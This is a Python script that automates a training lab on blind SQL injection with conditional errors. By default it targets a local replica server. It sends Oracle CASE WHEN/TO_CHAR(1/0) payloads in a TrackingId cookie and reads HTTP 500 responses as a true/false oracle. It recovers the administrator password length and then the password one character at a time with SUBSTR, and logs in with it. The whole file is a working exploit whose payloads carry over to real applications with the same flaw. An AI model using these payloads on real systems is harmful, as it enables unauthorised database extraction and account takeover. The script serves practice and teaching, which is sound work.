#!/usr/bin/env python3
"""
Automated solver for the "Blind SQL injection with conditional errors" lab
replica (server.py). Walks the exact solution steps from the lab write-up:

  1. baseline:  xyz' -> error, xyz'' -> no error
  2. confirm the injection is processed as SQL (dual / fake-table probes)
  3. confirm conditional errors: CASE WHEN (1=1) -> error, (1=2) -> no error
  4. confirm the users table and the 'administrator' user exist
  5. extract the password length with LENGTH(password)>N
  6. extract each character with SUBSTR(password,N,1)='c' over [a-z0-9]
  7. log in as administrator with the recovered password

Usage:  python3 solve.py [base_url]     (default http://127.0.0.1:8023)
"""

import re
import string
import sys
import urllib.error
import urllib.parse
import urllib.request

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8023").rstrip("/")
CHARSET = string.ascii_lowercase + string.digits
TRACKING_PREFIX = "Tracking" + "Id="
USERS = "users WHERE username='administrator'"


def errors(cookie_value):
    """Send a request with the given TrackingId cookie.

    Returns True when the server answered with its custom error page
    (HTTP 500) - i.e. the SQL query raised an error. That 500/200
    difference is the entire oracle.
    """
    req = urllib.request.Request(
        BASE + "/", headers={"Cookie": TRACKING_PREFIX + cookie_value}
    )
    try:
        with urllib.request.urlopen(req) as resp:
            return resp.status == 500
    except urllib.error.HTTPError as err:
        return err.code == 500


def cond(expr, source="dual"):
    """Payload template: error iff <expr> is true."""
    return (
        "xyz'||(SELECT CASE WHEN (" + expr + ") THEN TO_CHAR(1/0) "
        "ELSE '' END FROM " + source + ")||'"
    )


def test(expr, source="dual"):
    return errors(cond(expr, source))


def check(label, got, want):
    mark = "ok " if got == want else "FAIL"
    print(f"  [{mark}] {label} (got {'error' if got else 'no error'}, "
          f"expected {'error' if want else 'no error'})")
    if got != want:
        sys.exit(1)


def main():
    print(f"[*] target: {BASE}")

    print("[*] step 1: baseline quote behaviour")
    check("TrackingId=xyz", errors("xyz"), False)
    check("TrackingId=xyz'", errors("xyz'"), True)
    check("TrackingId=xyz''", errors("xyz''"), False)

    print("[*] step 2: injection is processed as SQL")
    check("SELECT '' FROM dual", errors("xyz'||(SELECT '' FROM dual)||'"), False)
    check("SELECT '' FROM fake_table",
          errors("xyz'||(SELECT '' FROM not_a_real_table)||'"), True)
    check("SELECT '' FROM users WHERE ROWNUM = 1",
          errors("xyz'||(SELECT '' FROM users WHERE ROWNUM = 1)||'"), False)

    print("[*] step 3: conditional errors")
    check("CASE WHEN (1=1)", test("1=1"), True)
    check("CASE WHEN (1=2)", test("1=2"), False)

    print("[*] step 4: users table / administrator user")
    check("users table exists", test("1=1", USERS), True)

    print("[*] step 5: password length")
    # LENGTH(password)>=N is true for N=1..L and false for N=L+1
    length = 1
    while length < 64 and test(f"LENGTH(password)>={length}", USERS):
        length += 1
    print(f"  length = {length - 1}")
    length -= 1
    if length == 0:
        sys.exit("could not determine password length")

    print("[*] step 6: password characters")
    password = []
    for pos in range(1, length + 1):
        for char in CHARSET:
            if test(f"SUBSTR(password,{pos},1)='{char}'", USERS):
                password.append(char)
                break
        else:
            sys.exit(f"no character matched at position {pos}")
        print(f"  pos {pos:2d}: {''.join(password)}")
    password = "".join(password)

    print("[*] step 7: logging in as administrator")
    data = urllib.parse.urlencode(
        {"username": "administrator", "password": password}
    ).encode()
    req = urllib.request.Request(BASE + "/login", data=data)
    with urllib.request.urlopen(req) as resp:
        body = resp.read().decode()
    if "Congratulations" in body:
        print(f"[+] SOLVED - administrator password: {password}")
        m = re.search(r'id="secret">([^<]+)<', body)
        if m:
            print(f"[+] completion secret: {m.group(1)}")
        else:
            print("[!] login succeeded but no completion secret found on page")
    else:
        sys.exit("login did not succeed")


if __name__ == "__main__":
    main()